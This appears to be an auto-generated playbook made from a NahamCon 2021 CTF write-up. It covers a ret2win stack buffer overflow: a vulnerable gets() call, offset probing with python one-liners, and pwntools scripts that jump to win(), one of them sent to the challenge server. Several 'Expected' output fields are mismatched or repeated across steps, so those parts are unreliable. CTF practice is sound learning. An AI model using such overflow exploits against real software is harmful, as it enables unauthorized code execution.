# ret2win

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9DC2BB8A1A190EC1`
> Repository: xnomas/Nahamcon-2021-Writeups
> Original path: ret2basic/README.md
> Source: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/ret2basic/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!

## Concept

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

## Objective

Reproduce the documented solution for ret2win and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Disassembly
- Disassembly (command 2)
- Proof of Concept
- Proof of Concept (command 2)

## Tools

python, pwntools, gdb, file

## Phases

### analysis: Disassembly

The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!

```c
main(void) {
	vuln();
	puts("Nope :(");
	return 0;
}
```

**Expected:** return to the win() function, which in short reads from a flag.

### analysis: Disassembly (command 2)

The main function: And what do we have to do? We have to return to the win() function, which in short reads from a flag.txt file. We can try and do this with pwntools!

```c
void vuln(void)
{
	char input[112];

	printf("Can you overflow this?: ");
	gets(input);
	return;
}
```

**Expected:** return to the win() function, which in short reads from a flag.

### analysis: Proof of Concept

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*112)" | ./ret2basic
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### analysis: Proof of Concept (command 2)

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*120)" | ./ret2basic
Can you overflow this?: free(): invalid pointer
Aborted

python3 -c "print('A'*135)" | ./ret2basic
Can you overflow this?: Segmentation fault
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### analysis: Proof of Concept (command 3)

First I tried calling: After some experimenting with gdb and dmesg, I got the following in gdb:

```bash
python3 -c "print('A'*125)" | ./ret2basic
Can you overflow this?: Segmentation fault
```

**Expected:** Code: Unable to access opcode bytes at RIP 0x4141414117.

### exploitation: Exploitation

Testing that our offset of 120 is correct:

```py
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = elf.process()

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	b'BB'
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

### exploitation: Exploitation (command 2)

Testing that our offset of 120 is correct:

```py
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = elf.process()

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	p64(elf.symbols['win'])
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

### exploitation: Exploitation (command 3)

Testing that our offset of 120 is correct:

```py
#!/usr/bin/env python3

from pwn import *

offset = 120

elf = ELF('./ret2basic')
p = remote('challenge.nahamcon.com',30413)

print(p.recvuntil(": "))

payload = [
	b'A'*offset,
	p64(elf.symbols['win'])
] 

payload = b''.join(payload)

p.sendline(payload)
p.interactive()
```

**Expected:** [ 6605.507489] ret2basic[3356]: segfault at 4242 ip 0000000000004242 sp 00007ffec4e5da80 error 14 in ret2basic[400000+1000]

## Source

- Repository: `xnomas/Nahamcon-2021-Writeups`
- Path: `ret2basic/README.md`
- Commit: `b043e15b29b0613b1f5748449a934c4a180fcdf8`
- URL: https://github.com/xnomas/Nahamcon-2021-Writeups/blob/b043e15b29b0613b1f5748449a934c4a180fcdf8/ret2basic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
